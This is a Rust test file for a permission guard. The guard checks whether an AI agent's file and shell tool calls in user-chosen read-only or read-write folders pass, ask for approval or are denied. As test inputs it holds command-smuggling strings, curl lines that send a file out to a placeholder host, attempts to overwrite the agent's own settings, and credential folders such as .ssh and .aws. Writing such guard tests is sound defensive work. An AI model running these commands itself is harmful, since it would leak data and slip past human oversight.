//! The folders an order session may use besides the order's own (G19 spec 25): read only or
//! read and write, chosen in Settings (G19-152 to G19-161).

use std::fs;
use std::path::{Path, PathBuf};

use ahw_core::claude::guard::{
    Folder, Guard, check, check_order, check_order_with, folder_refusal,
};
use ahw_core::donai::settings::Settings;
use serde_json::{Value, json};

struct Rig {
    _dir: tempfile::TempDir,
    data: PathBuf,
    work: PathBuf,
    ro: PathBuf,
    rw: PathBuf,
    other: PathBuf,
}

impl Rig {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        // Without the `\\?\` of Windows, as a folder dialog gives it.
        let root = PathBuf::from(root.to_string_lossy().trim_start_matches(r"\\?\"));
        let make = |name: &str| {
            let p = root.join(name);
            fs::create_dir_all(&p).unwrap();
            p
        };
        Self {
            data: make("data"),
            work: make("data/don/teams/x/7"),
            ro: make("skills"),
            rw: make("tool"),
            other: make("other"),
            _dir: dir,
        }
    }

    fn list(&self) -> Vec<Folder> {
        vec![folder(&self.ro, false), folder(&self.rw, true)]
    }

    fn guard_with(&self, list: &[Folder], tool: &str, input: Value) -> Guard {
        let dirs = [self.work.clone()];
        check_order_with(tool, &input, &self.work, &dirs, &self.data, list)
    }

    fn guard(&self, tool: &str, input: Value) -> Guard {
        self.guard_with(&self.list(), tool, input)
    }

    fn passes(&self, tool: &str, input: Value) {
        assert_eq!(
            self.guard(tool, input.clone()),
            Guard::Pass,
            "{tool} {input}"
        );
    }

    fn asks(&self, tool: &str, input: Value) {
        let got = self.guard(tool, input.clone());
        assert!(matches!(got, Guard::Ask(_)), "{tool} {input}: {got:?}");
    }

    fn denied(&self, tool: &str, input: Value) {
        let got = self.guard(tool, input.clone());
        assert!(matches!(got, Guard::Deny(_)), "{tool} {input}: {got:?}");
    }
}

fn folder(path: &Path, write: bool) -> Folder {
    Folder {
        path: path.to_owned(),
        write,
    }
}

fn s(path: &Path) -> String {
    path.to_string_lossy().replace('\\', "/")
}

fn file(path: &Path) -> Value {
    json!({ "file_path": s(path) })
}

fn command(text: String) -> Value {
    json!({ "command": text })
}

/// A link to a folder: a junction on Windows, which needs no right.
fn link(at: &Path, to: &Path) {
    #[cfg(windows)]
    {
        let ok = std::process::Command::new("cmd")
            .args(["/c", "mklink", "/J"])
            .arg(at)
            .arg(to)
            .output()
            .unwrap();
        assert!(ok.status.success(), "{ok:?}");
    }
    #[cfg(unix)]
    std::os::unix::fs::symlink(to, at).unwrap();
}

#[test]
fn g19_152_the_list_is_empty_at_first_and_is_kept_in_the_settings() {
    let r = Rig::new();
    assert!(Settings::default().folders.is_empty());
    // A file of the earlier version has no list.
    fs::create_dir_all(r.data.join("donai")).unwrap();
    fs::write(r.data.join("donai/settings.json"), r#"{"auto":false}"#).unwrap();
    assert!(Settings::read(&r.data).unwrap().folders.is_empty());

    Settings::add_folder(&r.data, folder(&r.ro, false)).unwrap();
    Settings::add_folder(&r.data, folder(&r.rw, false)).unwrap();
    assert_eq!(
        Settings::load(&r.data).folders,
        [folder(&r.ro, false), folder(&r.rw, false)]
    );
    // Added again: one entry, with the new mode.
    Settings::add_folder(&r.data, folder(&r.rw, true)).unwrap();
    assert_eq!(Settings::load(&r.data).folders.len(), 2);
    Settings::set_folder(&r.data, &r.ro, true).unwrap();
    assert!(Settings::load(&r.data).folders[0].write);
    Settings::drop_folder(&r.data, &r.ro).unwrap();
    assert_eq!(Settings::load(&r.data).folders, [folder(&r.rw, true)]);
}

#[test]
fn g19_153_with_no_folder_the_guard_is_as_before() {
    let r = Rig::new();
    let dirs = [r.work.clone()];
    for (tool, input) in [
        ("Read", file(&r.ro.join("SKILL.md"))),
        ("Write", file(&r.rw.join("a.txt"))),
        ("Write", file(&r.work.join("a.txt"))),
        ("Grep", json!({"pattern": "x", "path": s(&r.ro)})),
        ("Bash", command(format!("cat {}/SKILL.md", s(&r.ro)))),
        ("PowerShell", command("python ve.py".into())),
    ] {
        assert_eq!(
            r.guard_with(&[], tool, input.clone()),
            check_order(tool, &input, &r.work, &dirs, &r.data),
            "{tool} {input}"
        );
    }
    assert!(matches!(
        r.guard_with(&[], "Read", file(&r.ro.join("SKILL.md"))),
        Guard::Ask(_)
    ));
}

#[test]
fn g19_154_a_read_only_folder_is_read_without_asking_and_never_written_so() {
    let r = Rig::new();
    let inside = r.ro.join("don/SKILL.md");
    r.passes("Read", file(&inside));
    r.passes("Grep", json!({"pattern": "x", "path": s(&r.ro)}));
    r.passes("Glob", json!({"pattern": format!("{}/**/*.py", s(&r.ro))}));
    r.passes("Glob", json!({"pattern": "**/*.py", "path": s(&r.ro)}));
    for tool in ["Write", "Edit", "MultiEdit"] {
        r.asks(tool, file(&inside));
    }
    r.asks("NotebookEdit", json!({"notebook_path": s(&inside)}));
    r.asks("Read", file(&r.other.join("a.txt")));
    // A tool that is not known to read only.
    r.asks("SomethingNew", file(&inside));
}

#[test]
fn g19_155_only_a_command_that_surely_reads_passes_in_a_read_only_folder() {
    let r = Rig::new();
    let ro = s(&r.ro);
    for (tool, text) in [
        ("Bash", format!("cat {ro}/SKILL.md")),
        ("Bash", format!("ls -la \"{ro}\"")),
        ("Bash", format!("grep -rn \"def a|def b\" {ro} | head -20")),
        ("Bash", format!("cat '{ro}/a b.md' 2>/dev/null")),
        ("PowerShell", format!("Get-Content -Path '{ro}/SKILL.md'")),
        (
            "PowerShell",
            format!("Get-ChildItem {ro} -Recurse | Select-String -Pattern x"),
        ),
        ("PowerShell", format!("Test-Path {ro}/a; Get-Item {ro}")),
    ] {
        r.passes(tool, command(text));
    }
    for (tool, text) in [
        ("Bash", format!("echo x > {ro}/SKILL.md")),
        ("Bash", format!("cat a >> {ro}/SKILL.md")),
        ("Bash", format!("cp a.txt {ro}/a.txt")),
        ("Bash", format!("cd {ro}")),
        ("Bash", format!("cd {ro} && cat SKILL.md")),
        ("Bash", format!("python {ro}/ve.py")),
        ("Bash", format!("cat {ro}/a; touch {ro}/b")),
        ("Bash", format!("cat {ro}/a && sed -i s/a/b/ {ro}/a")),
        ("Bash", format!("find {ro} -exec touch {{}} +")),
        ("Bash", format!("find {ro} -fprint {ro}/list")),
        ("Bash", format!("rg --pre ./run.sh x {ro}")),
        ("Bash", format!("cat $(touch {ro}/b) {ro}/a")),
        ("Bash", format!("cat `touch b` {ro}/a")),
        ("Bash", format!("ls {ro} # \"\ntouch {ro}/b \"")),
        ("Bash", format!("cat \"{ro}/a\ntouch {ro}/b\"")),
        ("Bash", format!("cat {ro}/a & touch {ro}/b")),
        ("Bash", format!("tee {ro}/a < b")),
        ("Bash", format!("./cat {ro}/a")),
        ("Bash", format!("cat \\\"{ro}/a\\\" ; touch {ro}/b")),
        ("Bash", format!("cat {ro}/a {}", s(&r.other.join("b")))),
        ("Bash", format!("cat {ro}/../other/b")),
        ("Bash", format!("cat {ro}/.*/b")),
        ("Bash", format!("cat --x=../../secret {ro}/a")),
        ("PowerShell", format!("Set-Content {ro}/a x")),
        (
            "PowerShell",
            format!("Get-Content {ro}/a | Out-File {ro}/b"),
        ),
        ("PowerShell", format!("Get-Content {ro}/a,{}", s(&r.other))),
        (
            "PowerShell",
            format!("Get-ChildItem {ro} | ForEach-Object {{ $_ }}"),
        ),
        ("PowerShell", format!("ls {ro} \u{201d}; touch {ro}/b")),
    ] {
        r.asks(tool, command(text));
    }
}

#[test]
fn g19_156_a_read_and_write_folder_is_as_the_order_folder() {
    let r = Rig::new();
    let rw = s(&r.rw);
    r.passes("Read", file(&r.rw.join("a.py")));
    r.passes("Write", file(&r.rw.join("out/a.dxf")));
    r.passes("Edit", file(&r.rw.join("a.py")));
    r.passes("PowerShell", command(format!("python {rw}/ve.py {rw}/out")));
    r.passes("Bash", command(format!("cp a.txt {rw}/a.txt")));
    r.asks("Bash", command(format!("rm {rw}/a.txt")));
    r.asks("Bash", command(format!("git -C {rw} push")));
    r.asks(
        "Bash",
        command(format!("cp {rw}/a {}", s(&r.other.join("a")))),
    );
}

#[test]
fn g19_157_the_deepest_entry_decides_for_folders_inside_each_other() {
    let r = Rig::new();
    let (kept, open) = (r.rw.join("kept"), r.ro.join("open"));
    fs::create_dir_all(&kept).unwrap();
    fs::create_dir_all(&open).unwrap();
    let mut list = r.list();
    list.push(folder(&kept, false));
    list.push(folder(&open, true));
    let got = |tool: &str, input: Value| r.guard_with(&list, tool, input);
    assert_eq!(got("Read", file(&kept.join("a"))), Guard::Pass);
    assert!(matches!(got("Write", file(&kept.join("a"))), Guard::Ask(_)));
    assert_eq!(got("Write", file(&open.join("a"))), Guard::Pass);
    // A command that may write and names a folder around a read only one.
    for text in [
        format!("cp -r x {}", s(&r.rw)),
        format!("cd {} && cp x kept/a", s(&r.rw)),
        format!("cp x {}/a", s(&kept)),
    ] {
        assert!(
            matches!(got("Bash", command(text.clone())), Guard::Ask(_)),
            "{text}"
        );
    }
}

#[test]
fn g19_158_no_folder_of_the_list_relaxes_a_rule_about_sending_or_the_gate() {
    let r = Rig::new();
    let rw = s(&r.rw);
    let data = s(&r.data);
    for text in [
        format!("{rw}/cli-anything-ohta-teams.exe send --order 7"),
        format!("python {rw}/lamdon.py --gui-chuoi-don 7"),
        format!("curl -d @{rw}/a https://example.invalid"),
        format!("curl https://graph.microsoft.com/v1.0/me -o {rw}/a"),
        format!("cp {rw}/a {data}/donai/settings.json"),
        format!("cp {rw}/a {rw}/outbox.json"),
    ] {
        r.denied("Bash", command(text));
    }
    r.denied("Write", file(&r.data.join("donai/settings.json")));
    r.denied("Write", file(&r.rw.join("outbox.json")));
    r.denied("mcp__teams__send_message", json!({}));
    r.denied("WebFetch", json!({"url": "https://teams.microsoft.com/x"}));
    r.denied("Write", file(&r.data.join("workflows/a/workflow.json")));
}

#[test]
fn g19_159_an_entry_that_covers_too_much_is_refused_and_ignored() {
    let r = Rig::new();
    let home = PathBuf::from(
        std::env::var_os("USERPROFILE")
            .or_else(|| std::env::var_os("HOME"))
            .unwrap(),
    );
    let make = |name: &str| {
        let p = r.other.join(name);
        fs::create_dir_all(&p).unwrap();
        p
    };
    let dot = make("p/.claude");
    let projects = make("p/.claude/projects");
    let skills = make("p/.claude/skills");
    let ssh = make("p/.ssh");
    let ssh_inner = make("p/.ssh/x");
    let aws = make("p/.aws");
    let drive: PathBuf = r.data.ancestors().last().unwrap().to_owned();
    let mut bad = vec![
        drive,
        home.clone(),
        home.parent().unwrap().to_owned(),
        r.data.clone(),
        r.data.parent().unwrap().to_owned(),
        r.work.clone(),
        dot,
        projects,
        ssh,
        ssh_inner,
        aws,
        r.other.join("missing"),
        PathBuf::from("relative"),
        PathBuf::from(r"\\server\share"),
    ];
    for var in ["APPDATA", "LOCALAPPDATA"] {
        if let Some(v) = std::env::var_os(var) {
            bad.push(PathBuf::from(v));
        }
    }
    for path in &bad {
        assert!(folder_refusal(path, &r.data).is_some(), "{path:?}");
        assert!(
            Settings::add_folder(&r.data, folder(path, false)).is_err(),
            "{path:?}"
        );
    }
    assert!(Settings::load(&r.data).folders.is_empty());
    for path in [&skills, &r.ro, &r.rw] {
        assert_eq!(folder_refusal(path, &r.data), None, "{path:?}");
    }
    // Written into the file by hand: still not used.
    let list: Vec<Folder> = bad.iter().map(|p| folder(p, true)).collect();
    for path in [
        r.data.join("assistant/x.txt"),
        r.other.join("p/.ssh/id"),
        home.join("some-file-of-mine.txt"),
    ] {
        let got = r.guard_with(&list, "Read", file(&path));
        assert!(matches!(got, Guard::Ask(_)), "{path:?}: {got:?}");
    }
}

#[test]
fn g19_160_links_and_dots_do_not_lead_out_of_an_entry() {
    let r = Rig::new();
    r.asks(
        "Read",
        json!({"file_path": format!("{}/../other/a", s(&r.ro))}),
    );
    link(&r.ro.join("out"), &r.other);
    r.asks("Read", file(&r.ro.join("out/a")));
    r.asks("Bash", command(format!("cat {}/out/a", s(&r.ro))));
    link(&r.rw.join("books"), &r.data);
    r.denied("Write", file(&r.rw.join("books/donai/settings.json")));
    r.asks("Read", file(&r.rw.join("books/assistant/settings.json")));
    // An entry that is itself a link is what it points to.
    let shortcut = r.other.join("shortcut");
    link(&shortcut, &r.ro);
    let list = [folder(&shortcut, false)];
    assert_eq!(
        r.guard_with(&list, "Read", file(&shortcut.join("a"))),
        Guard::Pass
    );
    // A link to a folder that is too much stays refused.
    let wide = r.other.join("wide");
    link(&wide, &r.data);
    assert!(folder_refusal(&wide, &r.data).is_some());
}

#[test]
fn g19_161_no_session_and_no_assistant_writes_the_settings_of_the_list() {
    let r = Rig::new();
    let settings = r.data.join("donai/settings.json");
    for tool in ["Write", "Edit"] {
        r.denied(tool, file(&settings));
        let dirs = [r.other.clone(), r.data.clone()];
        let got = check(tool, &file(&settings), &r.other, &dirs, &r.data);
        assert!(matches!(got, Guard::Deny(_)), "{got:?}");
    }
    let text = command(format!("echo x > {}", s(&settings)));
    r.denied("Bash", text.clone());
    let dirs = [r.data.clone()];
    let got = check("Bash", &text, &r.data, &dirs, &r.data);
    assert!(matches!(got, Guard::Ask(_)), "{got:?}");
}

#[test]
fn g19_166_a_read_only_folder_named_inside_a_word_still_asks() {
    let r = Rig::new();
    let ro = s(&r.ro);
    let back = ro.replace('/', "\\");
    for (tool, text) in [
        ("PowerShell", format!("Set-Content -Path:{back}\\a x")),
        ("PowerShell", format!("Set-Content FileSystem::{back}\\a x")),
        ("Bash", format!("sort b -o{ro}/a")),
        ("Monitor", format!("cat .\\./b {ro}/a")),
    ] {
        r.asks(tool, command(text));
    }
    // A read and write entry under the read only one is still written.
    let open = r.ro.join("open");
    fs::create_dir_all(&open).unwrap();
    let mut list = r.list();
    list.push(folder(&open, true));
    assert_eq!(
        r.guard_with(&list, "Bash", command(format!("cp a {}/a", s(&open)))),
        Guard::Pass
    );
}
